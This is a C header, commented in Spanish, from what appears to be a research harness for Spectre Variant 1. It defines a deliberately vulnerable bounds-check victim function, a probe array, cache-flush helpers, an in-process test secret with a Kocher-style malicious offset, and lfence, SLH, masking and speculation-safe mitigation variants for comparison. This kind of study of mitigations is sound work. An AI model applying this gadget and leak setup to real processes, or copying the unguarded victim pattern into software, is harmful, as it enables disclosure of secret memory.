#ifndef SPECTRE_H
#define SPECTRE_H

#include "common.h"

#define ARRAY1_SIZE 16
#define ARRAY1_ALLOC 160
#define SECRET_LEN 40
#define ARRAY2_STRIDE 512
#define ARRAY2_SIZE (256 * ARRAY2_STRIDE)

/*
 * Layout del PoC original: array1 tiene 160 bytes (16 válidos y relleno) y
 * el secreto vive aparte, en .rodata. malicious_x se calcula como la
 * diferencia de direcciones, igual que en el código de Kocher. Es una
 * resta de punteros entre objetos, pero es la disposición que reproduce la
 * fuga en x86-64 con GCC y la que usa el artículo.
 */
static uint8_t array1[ARRAY1_ALLOC] = {
    1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16
};

static char secret_text[SECRET_LEN + 1] =
    "Spectre V1 test secret 0123456789ABCDEF!";
_Static_assert(sizeof(secret_text) - 1 == SECRET_LEN,
               "secret_text debe tener exactamente SECRET_LEN bytes");

/* Secreto binario reproducible: LCG de 64 bits, un byte alto por paso.
 * La misma secuencia se replica en analysis/ampliacion.py (phase23). */
static inline void secret_fill_random(unsigned long long seed) {
    unsigned long long state = seed;
    for (size_t i = 0; i < SECRET_LEN; i++) {
        state = state * 6364136223846793005ULL + 1442695040888963407ULL;
        secret_text[i] = (char)(state >> 56);
    }
    secret_text[SECRET_LEN] = '\0';
}

static uint8_t array2[ARRAY2_SIZE] __attribute__((aligned(64)));
#if defined(VARIANT_SLH)
/* Clang elimina un destino no observable; volatile conserva el acceso. */
static volatile uint8_t temp = 0;
#else
static uint8_t temp = 0;
#endif

/* Variable, no constante: E2 la expulsa de caché para alargar la ventana
 * especulativa del chequeo de límites, igual que el PoC original. */
static volatile unsigned int array1_size = ARRAY1_SIZE;

/* Retardo configurable entre la comprobación y el acceso que filtra (fase 27). */
static volatile unsigned int victim_delay_ops = 0;

static inline size_t malicious_x_for_byte(size_t byte) {
    return (size_t)((uintptr_t)secret_text - (uintptr_t)array1) + byte;
}

#if defined(VARIANT_LFENCE)
#define VARIANT_NAME "lfence"
#elif defined(VARIANT_SLH)
#define VARIANT_NAME "slh"
#elif defined(VARIANT_SSV)
#define VARIANT_NAME "ssv"
#elif defined(VARIANT_MASK)
#define VARIANT_NAME "mask"
#else
#define VARIANT_NAME "baseline"
#endif

/*
 * La variante base debe conservar un salto condicional real. Por eso el
 * Makefile compila E2/E3 con -fno-if-conversion -fno-if-conversion2.
 * La variante mask no debe contener un salto: el índice se anula si x está
 * fuera de rango, pero el acceso a array2 se ejecuta igual.
 */
__attribute__((noinline))
static void victim_function(size_t x) {
#if defined(VARIANT_LFENCE)
    if (x < array1_size) {
        lfence();
        temp &= array2[array1[x] * ARRAY2_STRIDE];
    }
#elif defined(VARIANT_SSV)
    if (x < array1_size) {
        size_t safe_x = __builtin_speculation_safe_value(x, (size_t)0);
        temp &= array2[array1[safe_x] * ARRAY2_STRIDE];
    }
#elif defined(VARIANT_MASK)
    size_t mask = -(size_t)(x < array1_size);
    size_t idx = x & mask;
    temp &= array2[array1[idx] * ARRAY2_STRIDE];
#else
    /* baseline y slh usan el mismo codigo fuente; la defensa SLH la
     * introduce el compilador con -mspeculative-load-hardening. */
    if (x < array1_size) {
        unsigned long dummy = (unsigned long)x;
        for (unsigned d = 0; d < victim_delay_ops; d++)
            __asm__ __volatile__("add $1, %0" : "+r"(dummy) :: "memory");
        (void)dummy;
        temp &= array2[array1[x] * ARRAY2_STRIDE];
    }
#endif
}

static inline void flush_array2(void) {
    for (size_t i = 0; i < 256; i++)
        clflush(&array2[i * ARRAY2_STRIDE]);
}

static inline void flush_array1_size(void) {
    clflush((volatile void *)&array1_size);
}

#endif
